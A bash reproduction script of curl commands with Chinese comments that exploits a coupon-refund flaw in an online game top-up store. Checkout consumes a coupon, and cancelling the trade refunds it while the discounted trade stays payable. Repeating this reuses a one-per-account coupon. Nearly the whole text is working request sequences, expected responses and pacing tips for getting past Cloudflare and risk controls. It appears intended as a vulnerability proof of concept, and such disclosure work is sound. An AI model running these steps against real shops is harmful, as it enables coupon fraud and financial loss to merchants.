# 优惠券 结算消耗 → 取消退券 → 原 trade 仍可支付 的业务逻辑复现
# 零真实支付：全程只到支付网关跳转为止，不填卡、不付款。
# 必须 --noproxy '*' 直连；同站请求串行 ≥5s（有 CF/风控）。

H="https://<SHOP_HOST>"
J="cookies.txt"                      # 自控会员会话
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(-b "$J" -c "$J" -A "$UA" --noproxy '*' -sS -H 'X-Requested-With: XMLHttpRequest')

# ---------- 1) 建未支付单（最小字段集；buy_now 路径通常绕过资料门） ----------
# product_csrf / category_id / type_id / userid 从目标商品页现场取
curl "${C[@]}" -X POST "$H/<locale>/directtopup/game_topup_buy" \
  --data-urlencode 'category_id=<CAT_ID>' \
  --data-urlencode 'type_id=<TYPE_ID>' \
  --data-urlencode 'topupType=<TYPE_ID>' \
  --data-urlencode 'buy_amount=1' \
  --data-urlencode 'userid=<UID>' \
  --data-urlencode 'section=buy_now' \
  --data-urlencode 'csrfToken=<PRODUCT_CSRF>'
# 期望：200 {"selector":"jQuery","redirect":[[ "/<locale>/cart/order_checkout?buy_now_orders=<ORDER_ID>" ]]}

# ---------- 2) 结算页：取 csrfToken / selected_coupons / 应付额 ----------
curl "${C[@]}" "$H/<locale>/cart/order_checkout?buy_now_orders=<ORDER_ID>" -o checkout.html
grep -oE 'name="csrfToken" value="[^"]+"' checkout.html
grep -oE 'name="selected_coupons" value="[^"]+"' checkout.html
grep -oE '(payPriceTotal|Total)[^<]{0,60}' checkout.html   # 基线：原价 / -折扣 / 应付

# ---------- 3) 结算：生成 trade（此时券被消耗） ----------
curl "${C[@]}" -X POST "$H/<locale>/cart/checkout?buy_now_orders=<ORDER_ID>" \
  --data-urlencode "checkOnOrders[]=<ORDER_ID>" \
  --data-urlencode "checkOnProductIds[]=<CAT_ID>-<TYPE_ID>" \
  --data-urlencode 'cartAction=checkOut' \
  --data-urlencode 'csrfToken=<CHECKOUT_CSRF>' \
  --data-urlencode 'bundle_key=' \
  --data-urlencode 'selected_coupons=<COUPON_TOKEN>'
# 期望：200 redirect 到 https://pay.<domain>/...?trade_id=<TRADE_ID>

# 判据 A：券从列表消失
curl "${C[@]}" "$H/<locale>/coupon/list" -o cp1.html
grep -c 'CouponItem' cp1.html        # 期望 0 / "No Coupons Available"

# ---------- 4) 取消订单：只删支付记录 + 退券 ----------
curl "${C[@]}" -X POST "$H/order/cancel" --data-urlencode "trade_id=<TRADE_ID>"
# 期望：200 提示 "Payment order P<TRADE_ID> has been deleted!"

# 判据 B：券回到列表且仍可用
curl "${C[@]}" "$H/<locale>/coupon/list" -o cp2.html
grep -c 'CouponItem' cp2.html        # 期望 1（注意状态里常仍显示 "x% Used"）

# ---------- 5) 关键：被取消的 trade 是否仍存活且保留折扣 ----------
curl "${C[@]}" "$H/trade/view?id=<TRADE_ID>" -o trade.html
grep -oE 'Pending Payment|Pay Now' trade.html
grep -oE '(Total Before Discounts|Discount|Total)[^<]{0,40}' trade.html
# 期望：仍 Pending Payment + Pay Now，金额仍为折后价

curl "${C[@]}" "$H/direct-purchase/pay_method_link?trade_id=<TRADE_ID>"
# 期望：200 {"redirect":[["https://pay.<domain>/select?trade_id=<TRADE_ID>&from=...]]}
# 说明折后价仍可在支付网关完成付款 —— 与已退回的券并存，形成「券 + 折扣」双份权益

# ---------- 6) 复用：同一张限领 1 张的券再走一遍 1-4 ----------
# 新建另一个单 → checkout（再次扣券，金额仍为折后价）→ cancel（再次退券）
# 两轮都成功 = 限领 1 张的券被重复消耗，产出 ≥2 张折扣可付 trade

# ---------- 阴性对照 ----------
# 把未持有券账号拿到/推测出的券码字符串直接作为 selected_coupons 提交：
# 服务端只认本账号券实例 token，通常静默忽略并按全价建单 → 说明缺陷在状态机退还，而非券码猜解。